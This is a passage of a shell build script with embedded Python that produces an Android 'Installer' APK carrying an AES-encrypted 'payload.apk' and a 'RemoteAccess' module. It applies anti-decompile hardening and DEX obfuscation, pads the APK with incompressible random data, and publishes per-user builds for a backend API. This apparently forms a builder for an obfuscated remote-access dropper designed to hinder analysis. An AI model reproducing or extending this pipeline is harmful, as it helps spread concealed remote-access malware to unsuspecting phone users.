        zf.writestr("payload.apk", f.read())
print("  AES-256 encrypted module written.")
PYEOF
    MODULE_SIZE=$(ls -lh "$MODULE_DST" | awk '{print $5}')
    echo "  Encrypted asset: installer/src/main/assets/module ($MODULE_SIZE)"

    cd "$ROOT_DIR"
    ./gradlew :installer:assembleRelease --no-daemon --stacktrace 2>&1

    INSTALLER_SRC="$ROOT_DIR/installer/build/outputs/apk/release/installer-release.apk"
    if [ ! -f "$INSTALLER_SRC" ]; then
        INSTALLER_SRC=$(find "$ROOT_DIR/installer/build/outputs/apk/release" -name "*.apk" 2>/dev/null | head -1)
    fi
    if [ -n "$INSTALLER_SRC" ] && [ -f "$INSTALLER_SRC" ]; then
        cp "$INSTALLER_SRC" "$ROOT_DIR/apk-output/Installer-release.apk"
        echo "  Installer APK: apk-output/Installer-release.apk"
        # Harden the Installer APK — signed with the shared debug keystore
        KEYSTORE="$DEBUG_KS_PATH"
        KEY_ALIAS="$DEBUG_KS_ALIAS"
        STORE_PASS="$DEBUG_KS_SPASS"
        KEY_PASS="$DEBUG_KS_KPASS"
        harden_apk "$ROOT_DIR/apk-output/Installer-release.apk"
        # DEX confusion on the installer (manifest/assets/module untouched)
        dex_confuse_apk "$ROOT_DIR/apk-output/Installer-release.apk"

        # ── 12a. Installer APK size customisation (Installer-release.apk) ─────
        # If BUILD_INSTALLER_SIZE_MB is set (>0), pad Installer-release.apk to
        # that size using incompressible high-entropy data. Default (0) keeps
        # the installer at its normal built size (~1-2 MB).
        INSTALLER_SIZE_MB="${BUILD_INSTALLER_SIZE_MB:-0}"
        if [ -n "${BUILD_INSTALLER_SIZE_MB:-}" ] && [ "$INSTALLER_SIZE_MB" -gt 0 ] 2>/dev/null; then
            INSTALLER_REL="$ROOT_DIR/apk-output/Installer-release.apk"
            INSTALLER_REL_SIZE=$(wc -c < "$INSTALLER_REL")
            INSTALLER_REL_TARGET=$(( INSTALLER_SIZE_MB * 1024 * 1024 ))
            INSTALLER_REL_PAD=$(( INSTALLER_REL_TARGET - INSTALLER_REL_SIZE ))
            if [ "$INSTALLER_REL_PAD" -gt 0 ]; then
                echo ""
                echo "==> Padding Installer-release.apk to ~${BUILD_INSTALLER_SIZE_MB}MB ..."
                echo "  Slim installer: $(ls -lh "$INSTALLER_REL" | awk '{print $5}') → target ${BUILD_INSTALLER_SIZE_MB}MB"
                INST_REL_TMP="$ROOT_DIR/apk-output/.inst_rel_tmp.apk"
                rm -f "$INST_REL_TMP"
                SLIM_APK="$INSTALLER_REL" FAT_TMP="$INST_REL_TMP" PAD_BYTES="$INSTALLER_REL_PAD" \
                python3 - << 'PYEOF'
import os, zipfile, shutil
src = os.environ["SLIM_APK"]
dst = os.environ["FAT_TMP"]
pad = int(os.environ["PAD_BYTES"])
state = 0x123456789ABCDEF0
BLOCK = 1024
chunks = []
remaining = pad
while remaining > 0:
    n = min(BLOCK, remaining)
    chunk = bytearray(n)
    for i in range(n):
        state = (state * 6364136223846793005 + 1442695040888963407) & 0xFFFFFFFFFFFFFFFF
        chunk[i] = (state >> 33) & 0xFF
    chunks.append(bytes(chunk))
    remaining -= n
padding = b''.join(chunks)
shutil.copy2(src, dst)
with zipfile.ZipFile(dst, "a") as zout:
    pi = zipfile.ZipInfo("res/raw/.pad")
    pi.compress_type = zipfile.ZIP_STORED
    pi.external_attr = 0o644 << 16
    zout.writestr(pi, padding)
print("  Padding entry written: %d bytes (ZIP_STORED, uncompressed, incompressible)" % pad)
PYEOF
                "$ZIPALIGN" -p -f 4 "$INST_REL_TMP" "$INSTALLER_REL" > /dev/null 2>&1 || true
                rm -f "$INST_REL_TMP"
                "$APKSIGNER" sign \
                    --ks "$DEBUG_KS_PATH" \
                    --ks-key-alias "$DEBUG_KS_ALIAS" \
                    --ks-pass "pass:$DEBUG_KS_SPASS" \
                    --key-pass "pass:$DEBUG_KS_KPASS" \
                    --v1-signing-enabled false \
                    --v2-signing-enabled true \
                    --v3-signing-enabled true \
                    --v4-signing-enabled true \
                    "$INSTALLER_REL" > /dev/null 2>&1 || true
                # Fallback jarsigner signing if apksigner unavailable
                sign_apk "$INSTALLER_REL" "$DEBUG_KS_PATH" "$DEBUG_KS_ALIAS" "$DEBUG_KS_SPASS" "$DEBUG_KS_KPASS" || true
                echo "  Installer-release.apk: $(ls -lh "$INSTALLER_REL" | awk '{print $5}')"
            fi
        fi

        # ── 12b. Fat standalone Installer APK (~46 MB) ───────────────────────────
        # Create a padded version of the installer similar to the module padding
        # so users can download both a normal installer and a larger one.
        INSTALLER_LARGE_TARGET_MB="${BUILD_INSTALLER_LARGE_SIZE_MB:-46}"
        INSTALLER_LARGE_TARGET_BYTES=$(( INSTALLER_LARGE_TARGET_MB * 1024 * 1024 ))
        INSTALLER_LARGE_APK="$ROOT_DIR/apk-output/Installer-large.apk"
        INSTALLER_HARDENED="$ROOT_DIR/apk-output/Installer-release.apk"

        if [ -f "$INSTALLER_HARDENED" ]; then
            # Build large variant with new UI flow
            echo ""
            echo "==> Building large variant installer with new UI flow..."
            touch "$ROOT_DIR/installer/build.large"
            # Need to rebuild with large flag - but easier to just rebuild
            cd "$ROOT_DIR"
            ./gradlew :installer:assembleRelease --no-daemon --stacktrace 2>&1 | tail -10
            LARGE_SRC="$ROOT_DIR/installer/build/outputs/apk/release/installer-release.apk"
            if [ ! -f "$LARGE_SRC" ]; then
                LARGE_SRC=$(find "$ROOT_DIR/installer/build/outputs/apk/release" -name "*.apk" 2>/dev/null | head -1)
            fi
            if [ -n "$LARGE_SRC" ] && [ -f "$LARGE_SRC" ]; then
                cp "$LARGE_SRC" "$INSTALLER_LARGE_APK"
            else
                cp "$INSTALLER_HARDENED" "$INSTALLER_LARGE_APK"
            fi
            rm -f "$ROOT_DIR/installer/build.large"
            # Full anti-decompile hardening on the large variant, then DEX confusion
            KEYSTORE="$DEBUG_KS_PATH"
            KEY_ALIAS="$DEBUG_KS_ALIAS"
            STORE_PASS="$DEBUG_KS_SPASS"
            KEY_PASS="$DEBUG_KS_KPASS"
            harden_apk "$INSTALLER_LARGE_APK"
            dex_confuse_apk "$INSTALLER_LARGE_APK"
            INST_SLIM_SIZE_BYTES=$(wc -c < "$INSTALLER_LARGE_APK")
            INST_PAD_BYTES=$(( INSTALLER_LARGE_TARGET_BYTES - INST_SLIM_SIZE_BYTES ))
            echo ""
            echo "==> Padding installer APK to ~${INSTALLER_LARGE_TARGET_MB}MB for standalone distribution ..."
            echo "  Slim installer: $(ls -lh "$LARGE_SRC" 2>/dev/null | awk '{print $5}') → target ${INSTALLER_LARGE_TARGET_MB}MB"
            if [ "$INST_PAD_BYTES" -gt 0 ]; then
                INST_FAT_TMP="$ROOT_DIR/apk-output/.inst_fat_tmp.apk"
                rm -f "$INST_FAT_TMP"
                SLIM_APK="$INSTALLER_LARGE_APK" FAT_TMP="$INST_FAT_TMP" PAD_BYTES="$INST_PAD_BYTES" \
                python3 - << 'PYEOF'
import os, zipfile, shutil

src = os.environ["SLIM_APK"]
dst = os.environ["FAT_TMP"]
pad = int(os.environ["PAD_BYTES"])

state = 0x123456789ABCDEF0
BLOCK = 1024
chunks = []
remaining = pad
while remaining > 0:
    n = min(BLOCK, remaining)
    chunk = bytearray(n)
    for i in range(n):
        state = (state * 6364136223846793005 + 1442695040888963407) & 0xFFFFFFFFFFFFFFFF
        chunk[i] = (state >> 33) & 0xFF
    chunks.append(bytes(chunk))
    remaining -= n
padding = b''.join(chunks)

shutil.copy2(src, dst)

with zipfile.ZipFile(dst, "a") as zout:
    pi = zipfile.ZipInfo("res/raw/.pad")
    pi.compress_type = zipfile.ZIP_STORED
    pi.external_attr = 0o644 << 16
    zout.writestr(pi, padding)

print("  Padding entry written: %d bytes (ZIP_STORED, uncompressed)" % pad)
PYEOF

                INST_FAT_ALIGNED="$ROOT_DIR/apk-output/.inst_fat_aligned.apk"
                rm -f "$INST_FAT_ALIGNED"
                "$ZIPALIGN" -p -f 4 "$INST_FAT_TMP" "$INST_FAT_ALIGNED" > /dev/null 2>&1 || true
                rm -f "$INST_FAT_TMP"
                "$APKSIGNER" sign \
                    --ks "$DEBUG_KS_PATH" \
                    --ks-key-alias "$DEBUG_KS_ALIAS" \
                    --ks-pass "pass:$DEBUG_KS_SPASS" \
                    --key-pass  "pass:$DEBUG_KS_KPASS" \
                    --v1-signing-enabled false \
                    --v2-signing-enabled true \
                    --v3-signing-enabled true \
                    --v4-signing-enabled true \
                    "$INST_FAT_ALIGNED" 2>&1 | sed 's/^/    /' || true
                # Fallback jarsigner signing if apksigner unavailable
                sign_apk "$INSTALLER_LARGE_APK" "$DEBUG_KS_PATH" "$DEBUG_KS_ALIAS" "$DEBUG_KS_SPASS" "$DEBUG_KS_KPASS" || true
                if [ -f "$INST_FAT_ALIGNED" ]; then
                    mv "$INST_FAT_ALIGNED" "$INSTALLER_LARGE_APK"
                    INST_FAT_SIZE=$(ls -lh "$INSTALLER_LARGE_APK" | awk '{print $5}')
                    echo "  Fat installer APK: apk-output/Installer-large.apk ($INST_FAT_SIZE)"
                else
                    echo "  WARNING: fat installer APK signing failed — keeping slim installer."
                    rm -f "$INST_FAT_ALIGNED"
                fi
            else
                echo "  APK already >= ${INSTALLER_LARGE_TARGET_MB}MB, no padding needed."
            fi
        fi
    else
        echo "  WARNING: installer release APK not produced."
    fi
else
    echo "  Skipping installer — main release APK missing."
fi

# ── 13. Per-user output directory (when invoked by /api/build/apk) ───────────
# Publish the two final hardened APKs under apk-output/<accessId>/ as
# Module.apk and Installer.apk so the backend can serve them per-user.
if [ -n "${BUILD_ACCESS_ID:-}" ]; then
    PER_USER_DIR="$ROOT_DIR/apk-output/$BUILD_ACCESS_ID"
    mkdir -p "$PER_USER_DIR"
    if [ -f "$ROOT_DIR/apk-output/RemoteAccess-release.apk" ]; then
        cp "$ROOT_DIR/apk-output/RemoteAccess-release.apk" "$PER_USER_DIR/Module.apk"
        echo "  Per-user Module:    $PER_USER_DIR/Module.apk"
    fi
    if [ -f "$ROOT_DIR/apk-output/Installer-release.apk" ]; then
        cp "$ROOT_DIR/apk-output/Installer-release.apk" "$PER_USER_DIR/Installer.apk"
        echo "  Per-user Installer: $PER_USER_DIR/Installer.apk"
    fi
    if [ -f "$ROOT_DIR/apk-output/Installer-large.apk" ]; then
        cp "$ROOT_DIR/apk-output/Installer-large.apk" "$PER_USER_DIR/Installer-large.apk"
        echo "  Per-user Installer-large: $PER_USER_DIR/Installer-large.apk"
    fi
fi

# ── Summary ────────────────────────────────────────────────────────────────────
echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "  BUILD COMPLETE"
ls -lh "$ROOT_DIR/apk-output/"*.apk 2>/dev/null | awk '{print "  "$9" ("$5")"}'
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
